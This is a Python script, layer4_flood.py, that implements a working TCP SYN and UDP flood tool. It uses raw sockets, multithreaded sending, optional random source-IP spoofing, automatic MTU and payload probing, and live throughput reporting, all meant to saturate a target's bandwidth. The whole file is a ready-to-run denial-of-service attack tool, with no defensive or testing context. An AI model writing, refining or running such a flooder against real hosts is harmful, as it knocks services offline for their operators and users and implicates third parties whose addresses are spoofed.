#!/usr/bin/env python3
"""
layer4_flood.py — TCP SYN / UDP flooder for bandwidth saturation.
Requires root (raw sockets). Linux / WSL2 / macOS.

Fixes:
  - Auto-detects real interface MTU from routing table
  - Startup self-test probes max working packet size
  - Uses real source IP by default (--spoof for spoofing)
  - Reports send errors instead of silently swallowing them
"""
import argparse
import os
import random
import re
import socket
import struct
import subprocess
import sys
import threading
import time

# ---------------------------------------------------------------------------
# Checksum helpers
# ---------------------------------------------------------------------------

def checksum(data: bytes) -> int:
    if len(data) % 2:
        data += b'\x00'
    s = 0
    for i in range(0, len(data), 2):
        w = (data[i] << 8) + data[i + 1]
        s += w
    s = (s >> 16) + (s & 0xFFFF)
    s += (s >> 16)
    return ~s & 0xFFFF

def tcp_checksum(src_ip: str, dst_ip: str, tcp_header: bytes, payload: bytes) -> int:
    pseudo = (socket.inet_aton(src_ip) + socket.inet_aton(dst_ip)
              + struct.pack('!BBH', 0, socket.IPPROTO_TCP,
                            len(tcp_header) + len(payload)))
    return checksum(pseudo + tcp_header + payload)

def udp_checksum(src_ip: str, dst_ip: str, udp_header: bytes, payload: bytes) -> int:
    pseudo = (socket.inet_aton(src_ip) + socket.inet_aton(dst_ip)
              + struct.pack('!BBH', 0, socket.IPPROTO_UDP,
                            len(udp_header) + len(payload)))
    return checksum(pseudo + udp_header + payload)

# ---------------------------------------------------------------------------
# Formatting
# ---------------------------------------------------------------------------

def human_rate(mbps: float) -> str:
    if mbps >= 1000.0:
        return f"{mbps / 1000.0:7.3f} Gbps"
    if mbps >= 1.0:
        return f"{mbps:7.3f} Mbps"
    return f"{mbps * 1000.0:7.3f} Kbps"

def human_bytes(n: float) -> str:
    for unit in ("B", "KB", "MB", "GB", "TB"):
        if n < 1024.0:
            return f"{n:7.2f} {unit}"
        n /= 1024.0
    return f"{n:7.2f} PB"

# ---------------------------------------------------------------------------
# MTU / route detection
# ---------------------------------------------------------------------------

def detect_route(target: str):
    """Returns (iface, mtu, local_src_ip). Falls back to (None, 1500, None)."""
    iface = None
    src = None
    mtu = 1500
    try:
        r = subprocess.run(['ip', 'route', 'get', target],
                           capture_output=True, text=True, timeout=3)
        m = re.search(r'dev (\S+)', r.stdout)
        if m:
            iface = m.group(1)
        m = re.search(r'src (\S+)', r.stdout)
        if m:
            src = m.group(1)
    except Exception:
        pass
    if iface:
        try:
            with open(f'/sys/class/net/{iface}/mtu') as f:
                mtu = int(f.read().strip())
        except Exception:
            pass
    return iface, mtu, src

# ---------------------------------------------------------------------------
# Packet builders
# ---------------------------------------------------------------------------

def build_ip_header(src_ip: str, dst_ip: str, protocol: int, payload_len: int,
                    ttl: int = 64, set_df: bool = True) -> bytes:
    version_ihl = 0x45
    total_len = 20 + payload_len
    ident = random.randint(0, 0xFFFF)
    flags_frag = 0x4000 if set_df else 0x0000
    src = socket.inet_aton(src_ip)
    dst = socket.inet_aton(dst_ip)
    header = struct.pack('!BBHHHBBH4s4s',
                          version_ihl, 0, total_len, ident, flags_frag,
                          ttl, protocol, 0, src, dst)
    chk = checksum(header)
    return struct.pack('!BBHHHBBH4s4s',
                       version_ihl, 0, total_len, ident, flags_frag,
                       ttl, protocol, chk, src, dst)

def build_tcp_syn(src_ip: str, dst_ip: str, src_port: int, dst_port: int,
                  seq: int, payload: bytes) -> bytes:
    hdr = struct.pack('!HHIIBBHHH', src_port, dst_port, seq, 0,
                      (5 << 4), 0x02, 65535, 0, 0)
    chk = tcp_checksum(src_ip, dst_ip, hdr, payload)
    hdr = struct.pack('!HHIIBBHHH', src_port, dst_port, seq, 0,
                      (5 << 4), 0x02, 65535, chk, 0)
    return hdr + payload

def build_udp(src_ip: str, dst_ip: str, src_port: int, dst_port: int,
              payload: bytes) -> bytes:
    hdr = struct.pack('!HHHH', src_port, dst_port, 8 + len(payload), 0)
    chk = udp_checksum(src_ip, dst_ip, hdr, payload)
    hdr = struct.pack('!HHHH', src_port, dst_port, 8 + len(payload), chk)
    return hdr + payload

def build_packet(mode: str, src_ip: str, dst_ip: str, src_port: int, dst_port: int,
                 payload: bytes, set_df: bool = True) -> bytes:
    if mode == 'tcp':
        l4 = build_tcp_syn(src_ip, dst_ip, src_port, dst_port,
                           random.randint(0, 0xFFFFFFFF), payload)
        proto = socket.IPPROTO_TCP
    else:
        l4 = build_udp(src_ip, dst_ip, src_port, dst_port, payload)
        proto = socket.IPPROTO_UDP
    ip = build_ip_header(src_ip, dst_ip, proto, len(l4), set_df=set_df)
    return ip + l4

# ---------------------------------------------------------------------------
# Self-test probe
# ---------------------------------------------------------------------------

def probe_max_payload(target: str, mode: str, mtu: int,
                      src_ip: str, dst_port: int) -> int:
    """Send test packets of decreasing size; return largest that succeeds."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    hdr_overhead = 20 + (20 if mode == 'tcp' else 8)
    ceiling = mtu - hdr_overhead

    candidates = []
    step = max(1, ceiling // 20)  # ~5% steps from ceiling down
    size = ceiling
    while size >= 64:
        candidates.append(size)
        size -= step
    candidates.extend([0])

    last_err = None
    try:
        for size in candidates:
            try:
                payload = os.urandom(size) if size > 0 else b''
                pkt = build_packet(mode, src_ip, target,
                                   random.randint(1024, 65535), dst_port,
                                   payload, set_df=True)
                sock.sendto(pkt, (target, dst_port))
                return size
            except OSError as e:
                last_err = e
                continue
    finally:
        try:
            sock.close()
        except OSError:
            pass

    raise RuntimeError(
        f"Self-test failed at every size down to header-only. "
        f"Last error: {last_err}. Try --spoof or check egress filtering.")

# ---------------------------------------------------------------------------
# Flooder
# ---------------------------------------------------------------------------

class Flooder:
    def __init__(self, target, port, mode, payload_size, threads, spoof,
                 mtu, src_ip):
        self.target = target
        self.port = port
        self.mode = mode
        self.payload_size = payload_size
        self.threads = threads
        self.spoof = spoof
        self.mtu = mtu
        self.real_src_ip = src_ip
        self.stop_event = threading.Event()
        self.lock = threading.Lock()
        self.packets_sent = 0
        self.bytes_sent = 0
        self.errors = 0
        self.first_error = None
        self.start_time = 0.0

    def _source_ip(self) -> str:
        if self.spoof:
            return ".".join(str(random.randint(1, 254)) for _ in range(4))
        return self.real_src_ip

    def _record_error(self, exc):
        with self.lock:
            self.errors += 1
            if self.first_error is None:
                self.first_error = f"{type(exc).__name__}: {exc}"

    def _worker(self):
        sock = None
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            try:
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 * 1024 * 1024)
            except OSError:
                pass
            while not self.stop_event.is_set():
                try:
                    src = self._source_ip()
                    payload = os.urandom(self.payload_size)
                    pkt = build_packet(self.mode, src, self.target,
                                       random.randint(1024, 65535), self.port,
                                       payload, set_df=True)
                    sock.sendto(pkt, (self.target, self.port))
                    with self.lock:
                        self.packets_sent += 1
                        self.bytes_sent += len(pkt)
                except OSError as e:
                    self._record_error(e)
        except Exception as e:
            self._record_error(e)
        finally:
            if sock is not None:
                try:
                    sock.close()
                except OSError:
                    pass

    def start(self):
        self.start_time = time.time()
        peak_mbps = 0.0
        last_pkts = last_bytes = 0
        last_time = self.start_time
        error_reported = False

        for i in range(self.threads):
            threading.Thread(target=self._worker, daemon=True,
                             name=f"flood-{i}").start()

        src_desc = "spoofed" if self.spoof else self.real_src_ip
        print(f"[*] Flooding {self.target}:{self.port} via {self.mode.upper()} "
              f"with {self.threads} threads, {self.payload_size}B payload, "
              f"MTU {self.mtu}, src {src_desc}")
        print(f"{'TIME':>7} | {'PPS':>10} | {'RATE':>12} | "
              f"{'TOTAL PKTS':>12} | {'TOTAL DATA':>12} | ERRORS")
        print("-" * 82)

        try:
            while True:
                time.sleep(1.0)
                now = time.time()
                with self.lock:
                    cur_pkts = self.packets_sent
                    cur_bytes = self.bytes_sent
                    errs = self.errors
                    fe = self.first_error

                if fe and not error_reported:
                    print(f"[!] First send error: {fe}", flush=True)
                    error_reported = True

                elapsed = now - last_time
                if elapsed <= 0:
                    continue
                delta_pkts = cur_pkts - last_pkts
                delta_bytes = cur_bytes - last_bytes
                pps = delta_pkts / elapsed
                mbps = (delta_bytes * 8) / 1_000_000 / elapsed
                peak_mbps = max(peak_mbps, mbps)

                last_pkts, last_bytes, last_time = cur_pkts, cur_bytes, now
                runtime = now - self.start_time

                print(f"{runtime:6.0f}s | {pps:10.0f} | {human_rate(mbps):>12} | "
                      f"{cur_pkts:12d} | {human_bytes(cur_bytes):>12} | {errs}",
                      flush=True)

        except KeyboardInterrupt:
            print("\n[!] Stopping...")
            self.stop_event.set()
            time.sleep(0.5)
            runtime = time.time() - self.start_time
            with self.lock:
                total_pkts = self.packets_sent
                total_bytes = self.bytes_sent
                errs = self.errors
                fe = self.first_error
            avg_mbps = ((total_bytes * 8) / 1_000_000) / runtime if runtime > 0 else 0.0
            print("\n[=] Final summary")
            print(f"    Runtime    : {runtime:.1f}s")
            print(f"    Packets    : {total_pkts:,}")
            print(f"    Data sent  : {human_bytes(total_bytes)}")
            print(f"    Avg rate   : {human_rate(avg_mbps)}")
            print(f"    Peak rate  : {human_rate(peak_mbps)}")
            print(f"    Errors     : {errs:,}")
            if fe:
                print(f"    First err  : {fe}")
            if runtime > 0:
                print(f"    Avg pps    : {total_pkts / runtime:,.0f}")
            print("[!] Done.")

# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(
        description="Layer 4 TCP SYN / UDP flooder for bandwidth saturation.")
    parser.add_argument("target")
    parser.add_argument("-p", "--port", type=int, default=80)
    parser.add_argument("-m", "--mode", choices=["tcp", "udp"], default="tcp")
    parser.add_argument("-s", "--payload-size", type=int, default=None,
                        help="Payload bytes (default: auto-probe finds max)")
    parser.add_argument("-t", "--threads", type=int,
                        default=max(4, (os.cpu_count() or 4) * 4))
    parser.add_argument("--mtu", type=int, default=None,
                        help="Override detected MTU")
    parser.add_argument("--spoof", action="store_true",
                        help="Use fully random source IPs (routing may fail on WSL2)")
    args = parser.parse_args()

    if os.geteuid() != 0:
        print("[!] Raw sockets require root.", file=sys.stderr)
        sys.exit(1)

    target_ip = socket.gethostbyname(args.target)
    iface, detected_mtu, src_ip = detect_route(target_ip)
    mtu = args.mtu if args.mtu is not None else detected_mtu

    print(f"[*] Target : {args.target} -> {target_ip}")
    if iface:
        print(f"[*] Route  : dev {iface}, MTU {mtu}")
    else:
        print(f"[*] Route  : (undetected) assuming MTU {mtu}")

    if not args.spoof and not src_ip:
        print("[!] Could not detect local source IP. Re-run with --spoof or "
              "check `ip route get <target>`.", file=sys.stderr)
        sys.exit(1)
    if not args.spoof:
        print(f"[*] Source : {src_ip} (real)")
    else:
        print(f"[*] Source : spoofed (random)")

    # ---- Self-test: find max working payload size ----
    print("[*] Self-test: probing max packet size...")
    try:
        max_ok = probe_max_payload(target_ip, args.mode, mtu,
                                   src_ip or "10.0.0.1", args.port)
        print(f"[*] Probe  : largest working payload = {max_ok}B")
    except RuntimeError as e:
        print(f"[!] {e}", file=sys.stderr)
        sys.exit(1)

    if args.payload_size is None:
        payload = max_ok
    elif args.payload_size > max_ok:
        print(f"[!] Requested {args.payload_size}B exceeds probed max "
              f"{max_ok}B — clamping.", file=sys.stderr)
        payload = max_ok
    else:
        payload = args.payload_size

    if payload <= 0:
        print("[!] Effective payload is zero — every packet is headers only. "
              "That's valid but the target will mostly drop them.", file=sys.stderr)

    flooder = Flooder(target_ip, args.port, args.mode, payload,
                      args.threads, args.spoof, mtu, src_ip or "10.0.0.1")
    flooder.start()

if __name__ == "__main__":
    main()